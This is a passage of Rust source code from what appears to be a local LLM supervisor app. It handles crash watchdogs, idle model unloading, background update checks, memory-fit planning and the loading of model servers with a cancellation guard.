                        ModelFormat::Mlx => "mlx-server",
                        ModelFormat::Splash => "splash-server",
                        ModelFormat::Moeshift => "moeshift-server",
                        ModelFormat::Basalt => "basalt-server",
                    };
                    let log_file = self.paths.logs().join(format!(
                        "{prefix}-{}.log",
                        Self::model_file_key(id)
                    ));
                    if let Some(m) = models.iter_mut().find(|m| m.id == *id) {
                        m.state = LoadState::Failed {
                            error: format!(
                                "{name} stopped unexpectedly (see {})",
                                log_file.display()
                            ),
                        };
                    }
                }
            }
        }
        if !crashed.is_empty() {
            self.sync_upstreams().await;
            self.sync_judge().await;
            self.emit_status();
        }

        // 2. Crash watchdog for the safety judge server (skip if a sync/start holds the lock).
        let judge_died = if let Ok(mut judge) = self.judge_server.try_lock() {
            if let Some(server) = judge.as_mut()
                && !server.is_running()
            {
                *judge = None;
                true
            } else {
                false
            }
        } else {
            false
        };
        if judge_died {
            tracing::warn!("watchdog: safety judge server exited unexpectedly");
            self.remember_pid("judge", None);
            let global_on = self.settings.lock().unwrap().judge;
            let fail_closed_judge = self.unavailable_judge("safety judge server exited unexpectedly");
            self.set_guard_judge(fail_closed_judge, global_on);
            *self.judge_status.lock().unwrap() = JudgeStatus::Failed {
                error: format!(
                    "Safety check model exited unexpectedly (see {})",
                    self.paths.logs().join("judge-server.log").display()
                ),
            };
            self.bus.emit(AppEvent::Judge);
        }

        // 2b. Reap idle warm MCP and stdio LSP child processes whose projects have no active turn
        // so RAM stays available for local model weights and KV caches.
        self.chats
            .reap_idle_mcp_managers(crate::agent::DEFAULT_MCP_IDLE_TIMEOUT);
        self.chats
            .reap_idle_lsp_managers(crate::agent::DEFAULT_LSP_IDLE_TIMEOUT);

        // 3. Idle auto-unload (only when no active guard call or chat turn is running).
        let Some(mins) = self.idle_unload_minutes().filter(|&m| m > 0) else {
            return;
        };
        if self.any_chat_busy() {
            return;
        }
        let timeout = Duration::from_secs(u64::from(mins) * 60);
        let now = Instant::now();
        let running_models: Vec<(String, String, u64)> = self
            .models
            .lock()
            .unwrap()
            .iter()
            .filter(|m| matches!(m.state, LoadState::Running { .. }))
            .map(|m| (m.id.clone(), m.name.clone(), m.memory))
            .collect();
        let running_ids: Vec<String> = running_models.iter().map(|(id, _, _)| id.clone()).collect();
        let to_unload = {
            let activity = self.last_activity.lock().unwrap();
            let active = self.active_calls.lock().unwrap();
            idle_models_to_unload(&running_ids, &activity, &active, now, timeout)
        };
        let (notify_unload, save_conversations) = {
            let s = self.settings.lock().unwrap();
            (s.notify_idle_unload, s.save_conversations)
        };
        for id in to_unload {
            // Re-verify busy / active / idle state right before unloading in case a request
            // arrived while a previous idle model was saving & stopping.
            if self.any_chat_busy() {
                break;
            }
            let still_idle = {
                let activity = self.last_activity.lock().unwrap();
                let active = self.active_calls.lock().unwrap();
                !idle_models_to_unload(std::slice::from_ref(&id), &activity, &active, Instant::now(), timeout)
                    .is_empty()
            };
            if !still_idle {
                continue;
            }
            let (model_name, freed_bytes) = running_models
                .iter()
                .find(|(rid, _, _)| rid == &id)
                .map(|(_, name, mem)| (name.clone(), *mem))
                .unwrap_or_else(|| (id.clone(), 0));
            tracing::info!("auto-unloading idle model {id} after {mins}m of inactivity");
            let stopped = self.unload_model_inner(Some(&id)).await;
            if stopped > 0 && notify_unload {
                let (title, subtitle, body) = format_idle_unload_notification(
                    &model_name,
                    mins,
                    freed_bytes,
                    save_conversations,
                );
                crate::notify::send_system_notification(&title, Some(&subtitle), &body, false);
            }
        }
    }

    /// Spawns the background health-watchdog, idle auto-unload loop, and weekly runtime
    /// auto-updater (`llama.cpp` + Apple Silicon MLX) on the current Tokio runtime.
    pub fn start_supervisor(self: &Arc<Self>) -> tokio::task::JoinHandle<()> {
        let app = Arc::downgrade(self);
        tokio::spawn(async move {
            let mut interval = tokio::time::interval(SUPERVISOR_INTERVAL);
            interval.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Skip);
            // Skip immediate first tick at startup.
            interval.tick().await;
            // Delay the first update checks slightly so startup stays snappy.
            let next_update_at = Arc::new(Mutex::new(Instant::now() + Duration::from_secs(20)));
            let update_running = Arc::new(AtomicBool::new(false));
            let next_app_update_at = Arc::new(Mutex::new(Instant::now() + Duration::from_secs(15)));
            let app_update_running = Arc::new(AtomicBool::new(false));
            let next_wt_cleanup_at = Arc::new(Mutex::new(Instant::now() + Duration::from_secs(45)));
            let wt_cleanup_running = Arc::new(AtomicBool::new(false));
            let call_detector = Arc::new(Mutex::new(superviser_speech::CallStartDetector::new()));
            loop {
                interval.tick().await;
                let Some(app) = app.upgrade() else {
                    break;
                };
                app.check_health_and_idle().await;

                // Opt-in, passive call-start notification (off by default; never auto-records).
                if app.speech.settings().notify_on_call_detected {
                    let already_recording =
                        app.speech.is_recording() || app.speech.is_dictating();
                    let det = Arc::clone(&call_detector);
                    if let Ok(Some(call_app)) = tokio::task::spawn_blocking(move || {
                        let detected = superviser_speech::detect_active_call_app();
                        det.lock()
                            .unwrap_or_else(|e| e.into_inner())
                            .observe(detected, already_recording, Instant::now())
                    })
                    .await
                    {
                        crate::notify::send_system_notification(
                            "Meeting detected",
                            Some(call_app),
                            "Open Desk mode and click Record whenever you'd like to transcribe this call.",
                            false,
                        );
                    }
                }

                let due_now = {
                    let next = *next_update_at.lock().unwrap();
                    Instant::now() >= next
                };
                if due_now
                    && app.settings.lock().unwrap().auto_update_runtimes
                    && !update_running.swap(true, Ordering::AcqRel)
                {
                    let app_bg = Arc::clone(&app);
                    let next_bg = Arc::clone(&next_update_at);
                    let running_bg = Arc::clone(&update_running);
                    tokio::spawn(async move {
                        struct RunningFlagGuard(Arc<AtomicBool>);
                        impl Drop for RunningFlagGuard {
                            fn drop(&mut self) {
                                self.0.store(false, Ordering::Release);
                            }
                        }
                        let _running_guard = RunningFlagGuard(running_bg);
                        let now = updates::now_unix_secs();
                        let state = RuntimeUpdateState::load(&app_bg.paths);
                        let backoff = if state.any_due_in(&app_bg.paths, now) {
                            let outcome = app_bg.check_runtime_updates(false).await;
                            if !outcome.errors.is_empty() {
                                // Offline or transient error: retry in 6 hours.
                                Duration::from_secs(6 * 60 * 60)
                            } else if outcome.deferred_mlx_in_use {
                                // MLX model is currently loaded: check again once idle.
                                Duration::from_secs(5 * 60)
                            } else {
                                // Check cheap timestamp gate hourly in case the app stays open for a week.
                                Duration::from_secs(60 * 60)
                            }
                        } else {
                            Duration::from_secs(60 * 60)
                        };
                        *next_bg.lock().unwrap() = Instant::now() + backoff;
                    });
                }

                let app_update_due_now = {
                    let next = *next_app_update_at.lock().unwrap();
                    Instant::now() >= next
                };
                if app_update_due_now
                    && app.settings.lock().unwrap().auto_check_app_updates
                    && !app_update_running.swap(true, Ordering::AcqRel)
                {
                    let app_bg = Arc::clone(&app);
                    let next_bg = Arc::clone(&next_app_update_at);
                    let running_bg = Arc::clone(&app_update_running);
                    tokio::spawn(async move {
                        struct RunningFlagGuard(Arc<AtomicBool>);
                        impl Drop for RunningFlagGuard {
                            fn drop(&mut self) {
                                self.0.store(false, Ordering::Release);
                            }
                        }
                        let _running_guard = RunningFlagGuard(running_bg);
                        let now = updates::now_unix_secs();
                        let state = app_bg.app_update_state();
                        let backoff = if state.is_due(now) {
                            let res = app_bg.check_app_update(false).await;
                            if res.last_error.is_some() {
                                Duration::from_secs(6 * 60 * 60)
                            } else {
                                Duration::from_secs(60 * 60)
                            }
                        } else {
                            Duration::from_secs(60 * 60)
                        };
                        // Also covers an update found by an earlier check (e.g. before a relaunch).
                        app_bg.download_app_update_in_background().await;
                        *next_bg.lock().unwrap() = Instant::now() + backoff;
                    });
                }

                // Periodic automatic cleanup of worktrees belonging to threads archived for >= N days.
                let wt_cleanup_due = {
                    let next = *next_wt_cleanup_at.lock().unwrap_or_else(|e| e.into_inner());
                    Instant::now() >= next
                };
                if wt_cleanup_due
                    && app.worktree_auto_cleanup_days().is_some()
                    && !wt_cleanup_running.swap(true, Ordering::AcqRel)
                {
                    let app_bg = Arc::clone(&app);
                    let next_bg = Arc::clone(&next_wt_cleanup_at);
                    let running_bg = Arc::clone(&wt_cleanup_running);
                    tokio::spawn(async move {
                        struct RunningFlagGuard(Arc<AtomicBool>);
                        impl Drop for RunningFlagGuard {
                            fn drop(&mut self) {
                                self.0.store(false, Ordering::Release);
                            }
                        }
                        let _running_guard = RunningFlagGuard(running_bg);
                        let report = app_bg.cleanup_archived_worktrees(true, false).await;
                        if report.removed_worktrees > 0 || report.removed_orphans > 0 {
                            tracing::info!(
                                "auto-cleaned {} archived worktree(s) and {} orphan dir(s), reclaimed {} bytes (skipped {} dirty, {} active)",
                                report.removed_worktrees,
                                report.removed_orphans,
                                report.reclaimed_bytes,
                                report.skipped_dirty,
                                report.skipped_active
                            );
                        }
                        *next_bg.lock().unwrap_or_else(|e| e.into_inner()) =
                            Instant::now() + Duration::from_secs(6 * 60 * 60);
                    });
                }
            }
        })
    }

    /// Memory the loaded and loading models take besides `except`: (model budget, RAM).
    fn used(models: &[LoadedModel], except: &str) -> (u64, u64) {
        models
            .iter()
            .filter(|m| m.id != except && !matches!(m.state, LoadState::Failed { .. }))
            .fold((0, 0), |(gpu, ram), m| (gpu + m.memory, ram + m.ram))
    }

    fn unloading_used(&self, except: &str) -> (u64, u64) {
        self.unloading_models
            .lock()
            .unwrap()
            .iter()
            .filter(|(id, _)| id.as_str() != except)
            .fold((0u64, 0u64), |(gpu, ram), (_, (m, r, _))| {
                (gpu.saturating_add(*m), ram.saturating_add(*r))
            })
    }

    fn remaining_hardware(&self, models: &[LoadedModel], except_id: &str) -> Option<Hardware> {
        let (used_gpu, used_ram) = Self::used(models, except_id);
        let (unloading_gpu, unloading_ram) = self.unloading_used(except_id);
        let hw = self.model_hardware();
        let model_budget = hw.model_budget.checked_sub(used_gpu.saturating_add(unloading_gpu))?;
        let ram_budget = hw.ram_budget.checked_sub(used_ram.saturating_add(unloading_ram))?;
        Some(Hardware { model_budget, ram_budget, ..hw })
    }

    fn fit_beside_with(&self, models: &[LoadedModel], model: &CatalogModel, id: &str, kv: KvType) -> Option<Fit> {
        let rem = self.remaining_hardware(models, id)?;
        model.fit_for_hardware_with_kv(&rem, kv, self.fit_options_for_model(id))
    }

    fn fit_beside_kv_in_ram(&self, models: &[LoadedModel], model: &CatalogModel, id: &str, kv: KvType) -> Option<Fit> {
        let rem = self.remaining_hardware(models, id)?;
        model.fit_kv_in_ram_with(&rem, kv, self.fit_options_for_model(id).context_target)
    }

    fn fit_beside_policy(&self, models: &[LoadedModel], model: &CatalogModel, id: &str, force_f16: bool) -> Option<Fit> {
        let rem = self.remaining_hardware(models, id)?;
        let opts = self.fit_options_for_model(id);
        if force_f16 {
            model.fit_with_tiers(rem.model_budget, KvType::F16, opts.context_target.tiers())
        } else {
            model.fit_for_hardware(&rem, opts)
        }
    }

    fn force_f16_kv(&self, model: &CatalogModel) -> bool {
        model.format.is_mlx()
            && matches!(
                mlx::find_mlx_runtime(&self.paths).map(|r| r.kind),
                Some(mlx::MlxBackendKind::VllmMlx)
            )
    }

    /// Whether `id` can load now, else what to unload first.
    pub fn room_for(&self, id: &str) -> anyhow::Result<Room> {
        let model = self.find_installed(id).with_context(|| format!("{id} is not installed"))?;
        let force_f16 = self.force_f16_kv(&model.model);
        let mut models = self.models.lock().unwrap().clone();
        // Account for detached on-demand loads that have been spawned but have not yet inserted
        // their `LoadState::Loading` entry into `self.models`, preventing concurrent memory races.
        let pending_ids: Vec<String> = self
            .on_demand_loads
            .lock()
            .unwrap()
            .keys()
            .filter(|pid| pid.as_str() != id && !models.iter().any(|m| m.id == **pid))
            .cloned()
            .collect();
        for pending_id in pending_ids {
            if let Some(pending) = self.find_installed(&pending_id) {
                let p_fit = if self.force_f16_kv(&pending.model) {
                    pending.model.fit_with_tiers(
                        self.model_hardware().model_budget,
                        KvType::F16,
                        self.fit_options_for_model(&pending.id).context_target.tiers(),
                    )
                } else {
                    self.fit_for_model_id(&pending.id, &pending.model)
                };
                if let Some(p_fit) = p_fit {
                    let p_ram = self
                        .model_hardware()
                        .host_ram_for(p_fit.required, p_fit.ram_only_bytes());
                    models.push(LoadedModel {
                        id: pending.id,
                        name: pending.model.name,
                        alias: pending.alias,
                        format: pending.model.format,
                        state: LoadState::Loading { progress: None, stage: None },
                        memory: p_fit.required,
                        speculative: None,
                        kv_in_ram: p_fit.kv_in_ram,
                        kv_ram_bytes: p_fit.kv_ram_bytes,
                        ram_offload_bytes: p_fit.ram_offload_bytes,
                        parallel: 1,
                        ram: p_ram,
                        load_id: 0,
                    });
                }
            }
        }
        if models.iter().any(|m| m.id == id && !matches!(m.state, LoadState::Loading { .. } | LoadState::Failed { .. }))
            || self.fit_beside_policy(&models, &model.model, id, force_f16).is_some()
        {
            return Ok(Room { fits: true, unload: Vec::new() });
        }
        // Unload the least recently used until it fits.
        let mut unload = Vec::new();
        while let Some(index) = models.iter().rposition(|m| matches!(m.state, LoadState::Running { .. })) {
            unload.push(models.remove(index).id);
            if self.fit_beside_policy(&models, &model.model, id, force_f16).is_some() {
                return Ok(Room { fits: false, unload });
            }
        }
        let loading: Vec<String> = models
            .iter()
            .filter(|m| m.id != id && matches!(m.state, LoadState::Loading { .. }))
            .map(|m| m.name.clone())
            .collect();
        let fits_alone = if force_f16 {
            model
                .model
                .fit_with_tiers(
                    self.model_hardware().model_budget,
                    KvType::F16,
                    self.fit_options_for_model(id).context_target.tiers(),
                )
                .is_some()
        } else {
            self.fit_for_model_id(id, &model.model).is_some()
        };
        if !loading.is_empty() && fits_alone {
            bail!("{} is still loading; wait for it or unload it first", loading.join(" and "));
        }
        bail!("{} doesn't fit in this machine's memory", model.model.name)
    }

    /// Safe unique file stem for a model id (avoids alias collisions in `.pid` and `.log` files).
    fn model_file_key(id: &str) -> String {
        let key: String = id
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-') { c } else { '_' })
            .collect();
        if key.is_empty() || key == "." || key == ".." { "model".into() } else { key }
    }

    fn emit_status(&self) {
        self.bus.emit(AppEvent::Status(self.status()));
    }

    /// Loads `id` in its own model server (`llama-server` for GGUF, or `mlx_lm.server` / `vllm-mlx`
    /// for MLX) beside the loaded models, if it fits, and points the guard (and OpenCode) at it.
    /// Emits `AppEvent::Status` on every state change.
    pub async fn load_model(&self, id: &str) -> anyhow::Result<()> {
        if crate::peers::is_remote_model_id(id) {
            if self.peers.remote_model(id).is_some() {
                return Ok(());
            }
            bail!("That model's machine isn't reachable right now, or no longer shares it (Settings → Machines).");
        }
        // Wait for any in-flight unload of the same model to finish `save_conversation` and stop
        // its server so we never double-allocate GPU RAM or race on its slot/PID files.
        loop {
            let rx = self
                .unloading_models
                .lock()
                .unwrap()
                .get(id)
                .map(|(_, _, rx)| rx.clone());
            let Some(mut rx) = rx else { break };
            let _ = rx.wait_for(|done| *done).await;
        }
        let model = self.find_installed(id).with_context(|| format!("{id} is not installed"))?;
        let is_mlx = model.model.format.is_mlx();
        let is_splash = model.model.format.is_splash();
        let is_moeshift = model.model.format.is_moeshift();
        let is_basalt = model.model.format.is_basalt();
        let is_gguf = model.model.format.is_gguf();
        let entry = model.entry_path().context("model has no entry path")?;
        let llama_binary = if is_gguf {
            Some(
                runtime::find_llama_server_in(&self.paths)
                    .context("llama-server was not found (install llama.cpp, or set SUPERVISER_LLAMA_SERVER)")?,
            )
        } else {
            None
        };
        let existing_mlx_runtime = if is_mlx {
            if !mlx::is_supported_platform() {
                bail!("MLX models require a Mac with Apple Silicon.");
            }
            mlx::find_mlx_runtime(&self.paths)
        } else {
            None
        };
        let existing_splash_runtime = if is_splash {
            if !splash::is_supported_platform() {
                bail!("Splash models require an Apple M3 or newer Mac running macOS 26.4 or later.");
            }
            splash::resolve_splash(Some(&self.paths))
        } else {
            None
        };
        let existing_moeshift_runtime = if is_moeshift {
            if !moeshift::is_supported_platform() {
                bail!("{}", moeshift::unsupported_reason());
            }
            moeshift::resolve_moeshift(Some(&self.paths))
        } else {
            None
        };
        let existing_basalt_runtime = if is_basalt {
            if !basalt::is_supported_platform() {
                bail!("{}", basalt::unsupported_reason());
            }
            basalt::resolve_basalt(Some(&self.paths))
        } else {
            None
        };
        let needs_mlx_setup = is_mlx && existing_mlx_runtime.is_none();
        let needs_splash_setup = is_splash && existing_splash_runtime.is_none();
        let needs_moeshift_setup = is_moeshift && existing_moeshift_runtime.is_none();
        let needs_basalt_setup = is_basalt && existing_basalt_runtime.is_none();
        secrets::upstream_api_key(&self.paths)?;
        let load_id = self.next_load_id.fetch_add(1, Ordering::Relaxed);
        let file_key = Self::model_file_key(id);
        let curated = self.catalog.curated_for(&model.model.repo, model.model.format);
        let spec_n_max = curated.and_then(|m| m.spec_draft_n_max).unwrap_or(DEFAULT_SPEC_DRAFT_N_MAX);
        let mmproj_path = if is_mlx || is_basalt {
            None
        } else {
            runtime::find_companion_mmproj(&entry)
        };
        let mmproj_bytes = mmproj_path
            .as_deref()
            .and_then(|p| std::fs::metadata(p).ok())
            .map_or(0, |m| m.len());
        let companion_engram = if is_gguf && (model.model.lazy_bytes > 0 || is_qwen4_model(&model.model)) {
            runtime::find_companion_engram(&entry)
        } else {
            None
        };
        let ple_path = companion_engram.as_ref().map(|e| e.path.clone());
        let effective_engram_bytes = companion_engram
            .as_ref()
            .map_or(model.model.lazy_bytes, |e| e.size.max(model.model.lazy_bytes));
        let force_f16 = matches!(
            existing_mlx_runtime.as_ref().map(|r| r.kind),
            Some(mlx::MlxBackendKind::VllmMlx)
        );
        // Check the room and claim it in one go, so two loads can't both take it.
        let claimed = 'claim: {
            let mut models = self.models.lock().unwrap();
            if let Some(existing) = models.iter().find(|m| m.id == id) {
                match existing.state {
                    LoadState::Running { .. } => break 'claim None,
                    LoadState::Loading { .. } => bail!("{} is already loading", model.model.name),
                    LoadState::Failed { .. } => {}
                }
            }
            let fit = match self.fit_beside_policy(&models, &model.model, id, force_f16) {
                Some(fit) => fit,
                None => {
                    let others: Vec<&str> = models
                        .iter()
                        .filter(|m| m.id != id && !matches!(m.state, LoadState::Failed { .. }))
                        .map(|m| m.name.as_str())
                        .collect();
                    if others.is_empty() {
                        bail!("{} doesn't fit in this machine's memory", model.model.name);
                    }
                    bail!("{} doesn't fit beside {}; unload one first", model.model.name, others.join(" and "));
                }
            };
            let (gpu_used, ram_used) = Self::used(&models, id);
            let (unloading_gpu, unloading_ram) = self.unloading_used(id);
            let gpu_used = gpu_used.saturating_add(unloading_gpu);
            let ram_used = ram_used.saturating_add(unloading_ram);
            let hw = self.model_hardware();
            // Only load companion mmproj if its weights also fit in the remaining GPU budget.
            let (active_mmproj, active_mmproj_bytes) = if mmproj_bytes > 0
                && gpu_used
                    .saturating_add(fit.required)
                    .saturating_add(mmproj_bytes)
                    <= hw.model_budget
            {
                (mmproj_path.clone(), mmproj_bytes)
            } else {
                if mmproj_bytes > 0 {
                    tracing::info!(
                        "{}: skipping companion vision projector ({} MiB) to stay within memory budget",
                        model.alias,
                        mmproj_bytes >> 20
                    );
                }
                (None, 0)
            };
            let base_gpu = fit.required.saturating_add(active_mmproj_bytes);
            let spare_gpu = hw.model_budget.saturating_sub(gpu_used.saturating_add(base_gpu));
            let (speculative, draft_reserve) = if !is_gguf {
                (Speculative::None, 0)
            } else {
                runtime::detect_speculative(&entry, spare_gpu, spec_n_max)
            };
            let base_model_memory = base_gpu.saturating_add(draft_reserve);
            let base_host_ram = hw.host_ram_for(base_model_memory, fit.ram_only_bytes());
            let (initial_lazy_engram, engram_ram_reserve) = if is_gguf && effective_engram_bytes > 0 {
                let spare_ram = hw.ram_budget.saturating_sub(ram_used.saturating_add(base_host_ram));
                let keep_threshold = effective_engram_bytes
                    .saturating_add(effective_engram_bytes / 10);
                if spare_ram >= keep_threshold {
                    (LazyEngram::KeepInRam, effective_engram_bytes)
                } else {
                    (LazyEngram::StreamFromDisk, 0)
                }
            } else {
                (LazyEngram::None, 0)
            };
            let (initial_parallel, parallel_reserve) = if !is_gguf {
                (1, 0)
            } else {
                let spare_gpu_after_draft = spare_gpu.saturating_sub(draft_reserve);
                let spare_ram_after_model = hw.ram_budget.saturating_sub(
                    ram_used
                        .saturating_add(base_host_ram)
                        .saturating_add(engram_ram_reserve),
                );
                let spare_for_slots = if fit.kv_in_ram || !hw.has_discrete_gpu() {
                    spare_gpu_after_draft.min(spare_ram_after_model)
                } else {
                    spare_gpu_after_draft
                };
                runtime::recommended_parallel_slots(&model.model, &fit, spare_for_slots)
            };
            let (parallel_gpu_reserve, parallel_ram_reserve) =
                Self::split_parallel_reserve(fit.kv_in_ram, &hw, parallel_reserve);
            let model_memory = base_model_memory.saturating_add(parallel_gpu_reserve);
            let model_host_ram = hw.host_ram_for(
                model_memory,
                fit.ram_only_bytes().saturating_add(parallel_ram_reserve),
            );
            let prompt_cache = if !is_gguf {
                0
            } else {
                let extra_ram = hw.host_ram_for(
                    active_mmproj_bytes
                        .saturating_add(draft_reserve)
                        .saturating_add(parallel_gpu_reserve),
                    engram_ram_reserve.saturating_add(parallel_ram_reserve),
                );
                model.model.prompt_cache_for_hardware(
                    &fit,
                    &hw,
                    hw.ram_budget.saturating_sub(ram_used.saturating_add(extra_ram)),
                )
            };
            models.retain(|m| m.id != id);
            let state = LoadState::Loading {
                progress: Some(if needs_mlx_setup || needs_splash_setup || needs_moeshift_setup || needs_basalt_setup { 0.04 } else { 0.03 }),
                stage: Some(
                    if needs_mlx_setup {
                        "Setting up MLX runtime (first time only)…"
                    } else if needs_splash_setup {
                        "Downloading Splash runtime (first time only)…"
                    } else if needs_moeshift_setup {
                        "Setting up MoEShift runtime (first time only)…"
                    } else if needs_basalt_setup {
                        "Downloading Basalt runtime (first time only)…"
                    } else if is_mlx {
                        "Starting MLX server…"
                    } else if is_splash {
                        "Starting Splash server…"
                    } else if is_moeshift {
                        "Checking SSD experts…"
                    } else if is_basalt {
                        "Starting Basalt server…"
                    } else {
                        "Starting llama-server…"
                    }
                    .into(),
                ),
            };
            models.insert(
                0,
                LoadedModel {
                    id: id.to_string(),
                    name: model.model.name.clone(),
                    alias: model.alias.clone(),
                    format: model.model.format,
                    state,
                    memory: model_memory,
                    speculative: if is_splash {
                        Some("DFlash 2".into())
                    } else {
                        speculative.label()
                    },
                    kv_in_ram: fit.kv_in_ram,
                    kv_ram_bytes: fit.kv_ram_bytes,
                    ram_offload_bytes: fit.ram_offload_bytes,
                    parallel: initial_parallel,
                    ram: model_host_ram
                        .saturating_add(engram_ram_reserve)
                        .saturating_add(prompt_cache),
                    load_id,
                },
            );
            Some((
                fit,
                prompt_cache,
                speculative,
                draft_reserve,
                active_mmproj,
                active_mmproj_bytes,
                initial_lazy_engram,
                engram_ram_reserve,
                initial_parallel,
                parallel_reserve,
            ))
        };
        let Some((
            mut fit,
            mut prompt_cache,
            initial_speculative,
            mut draft_reserve,
            mmproj_path,
            mut mmproj_reserve,
            initial_lazy_engram,
            mut engram_ram_reserve,
            initial_parallel,
            mut parallel_reserve,
        )) = claimed else {
            self.touch(id);
            self.sync_upstreams().await;
            self.emit_status();
            return Ok(());
        };
        // Cancellation-safety guard: if `load_model` is dropped mid-await (e.g., an HTTP client
        // disconnects during on-demand load), remove the stuck `LoadState::Loading` entry, stop
        // any spawned server process group, and clear its PID file so future loads never wedge.
        struct LoadCancelGuard<'a> {
            app: &'a App,
            id: String,
            file_key: String,
            load_id: u64,
            armed: bool,
        }
        impl Drop for LoadCancelGuard<'_> {
            fn drop(&mut self) {
                if !self.armed {
                    return;
                }
                let removed_mem = {
                    let mut models = self.app.models.lock().unwrap_or_else(|e| e.into_inner());
                    let pos = models.iter().position(|m| {
                        m.id == self.id
                            && m.load_id == self.load_id
                            && matches!(m.state, LoadState::Loading { .. })
                    });
                    pos.map(|idx| {
                        let m = models.remove(idx);
                        (m.memory, m.ram)
                    })
                };
                if let Some(pid) = self.app.loading_pids.lock().unwrap_or_else(|e| e.into_inner()).remove(&self.load_id) {
                    let initial_cmd = read_live_pid_command_sync(pid);
                    #[cfg(unix)]
                    {
                        use superviser_core::runtime::{SIGTERM, signal_group, signal_pid};
                        signal_group(pid, SIGTERM);
                        signal_pid(pid, SIGTERM);
                    }
                    let superseded = self
                        .app
                        .models
                        .lock()
                        .unwrap_or_else(|e| e.into_inner())
                        .iter()
                        .any(|m| m.id == self.id && m.load_id != self.load_id);
                    if !superseded {
                        let _ = std::fs::remove_file(
                            self.app.paths.run().join(format!("{}.pid", self.file_key)),
                        );
                    }
                    if let (Some((gpu_mem, ram_mem)), Ok(handle)) =
                        (removed_mem, tokio::runtime::Handle::try_current())
                    {
                        let unloading = Arc::clone(&self.app.unloading_models);
                        let model_id = self.id.clone();
                        let (tx, rx) = tokio::sync::watch::channel(false);
                        let inserted = {
                            let mut map = unloading.lock().unwrap_or_else(|e| e.into_inner());
                            if map.contains_key(&model_id) {
                                false
                            } else {
                                map.insert(model_id.clone(), (gpu_mem, ram_mem, rx));
                                true
                            }
                        };
                        handle.spawn(async move {
                            terminate_loading_pid(pid, initial_cmd).await;
                            if inserted {
                                unloading.lock().unwrap_or_else(|e| e.into_inner()).remove(&model_id);
                                let _ = tx.send(true);
                            }
                        });
                    } else {
                        #[cfg(unix)]
                        if initial_cmd.is_some()
                            && read_live_pid_command_sync(pid) == initial_cmd
                        {
                            use superviser_core::runtime::{SIGKILL, signal_group, signal_pid};
                            signal_group(pid, SIGKILL);
                            signal_pid(pid, SIGKILL);
                        }
                    }
                }
                if removed_mem.is_some() {
                    self.app.emit_status();
                }
            }
        }
        let mut cancel_guard = LoadCancelGuard {
            app: self,
            id: id.to_string(),
            file_key: file_key.clone(),
            load_id,
            armed: true,
        };
        self.emit_status();
        let parallel_suffix = if initial_parallel > 1 {
            format!(", {initial_parallel} parallel slots (unified KV)")
        } else {
            String::new()
        };
        tracing::info!(
            "{} ({}): {} context ({}{}), {} MiB for saved conversations, speculative: {}{}",
            model.alias,
            model.model.format.label(),
            format_context(fit.context),
            fit.kv.short_label(),
            if fit.kv_in_ram { " KV in RAM" } else { "" },
            prompt_cache >> 20,
            initial_speculative.label().as_deref().unwrap_or("off"),
            parallel_suffix,
        );
        let log_file = self.paths.logs().join(format!(
            "{}-{file_key}.log",
            if is_mlx {
                "mlx-server"
            } else if is_splash {
                "splash-server"
            } else if is_moeshift {
                "moeshift-server"
            } else if is_basalt {
                "basalt-server"
            } else {
                "llama-server"
            }
        ));
        let save_conversations_pref = self.settings.lock().unwrap().save_conversations;
        let save_conversations = is_gguf && save_conversations_pref;
        let slot_dir = match save_conversations.then(|| self.conversations.prepare()) {
            Some(Ok(dir)) => Some(dir.to_path_buf()),
            Some(Err(e)) => {
                tracing::warn!("saved conversations: {e}");
                None
            }
            None => None,
        };
        let still_active = || self.models.lock().unwrap().iter().any(|m| m.id == id && m.load_id == load_id);
        let clear_pid_if_owned = || {
            // Only remove the PID file if no newer load for the same model id has superseded us.
            let superseded = self
                .models
                .lock()
                .unwrap()
                .iter()
                .any(|m| m.id == id && m.load_id != load_id);
            if !superseded {
                self.remember_pid(&file_key, None);
            }
        };
        let started: anyhow::Result<(ModelServer, bool)> = async {
            if is_mlx {
                let (mlx_rt, auto_installed) = match existing_mlx_runtime {
                    Some(rt) => (rt, false),
                    None => {
                        let rt = mlx::install_managed_runtime_with_progress(&self.paths, |frac, stage| {
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(frac),
                                    stage: Some(stage.to_string()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: frac,
                                stage: stage.to_string(),
                            });
                        })
                        .await?;
                        self.bus.emit(AppEvent::Discovery);
                        (rt, true)
                    }
                };
                if !still_active() {
                    bail!("{} was unloaded while it loaded", model.model.name);
                }
                let mut config = MlxServerConfig {
                    runtime: mlx_rt,
                    model_dir: entry.clone(),
                    alias: model.alias.clone(),
                    context: fit.context,
                    port: runtime::free_port()?,
                    api_key_file: self.paths.upstream_api_key(),
                    log_file: log_file.clone(),
                    sampling: self.effective_sampling_for_model(id, curated.and_then(|m| m.sampling)),
                    kv: fit.kv,
                };
                loop {
                    if !still_active() {
                        bail!("{} was unloaded while it loaded", model.model.name);
                    }
                    let ephemeral_key = secrets::EphemeralKeyFile::create(&self.paths)?;
                    let mut attempt_cfg = config.clone();
                    attempt_cfg.api_key_file = ephemeral_key.path().to_path_buf();
                    let mut server = MlxServer::start(attempt_cfg)
                        .await?
                        .with_ephemeral_key_file(ephemeral_key);
                    if let Some(pid) = server.pid() {
                        self.loading_pids.lock().unwrap().insert(load_id, pid);
                        self.remember_pid_port(&file_key, pid, Some(config.port));
                    }
                    if !still_active() {
                        self.loading_pids.lock().unwrap().remove(&load_id);
                        clear_pid_if_owned();
                        server.stop().await;
                        bail!("{} was unloaded while it loaded", model.model.name);
                    }
                    match server
                        .wait_ready_with_progress(LOAD_TIMEOUT, |p| {
                            let fraction = if auto_installed {
                                (0.38 + p.fraction * 0.61).min(0.99)
                            } else {
                                p.fraction
                            };
                            if let Some(m) = self
                                .models
                                .lock()
                                .unwrap()
                                .iter_mut()
                                .find(|m| m.id == id && m.load_id == load_id)
                            {
                                m.state = LoadState::Loading {
                                    progress: Some(fraction),
                                    stage: Some(p.stage.clone()),
                                };
                            }
                            self.bus.emit(AppEvent::LoadProgress {
                                model: id.to_string(),
                                name: model.model.name.clone(),
                                progress: fraction,
                                stage: p.stage,
                            });
                        })
                        .await
                    {
                        Ok(()) => {
                            let vision_enabled = !matches!(server.kind, mlx::MlxBackendKind::MlxLm);
                            break anyhow::Ok((ModelServer::Mlx(server), vision_enabled));
                        }
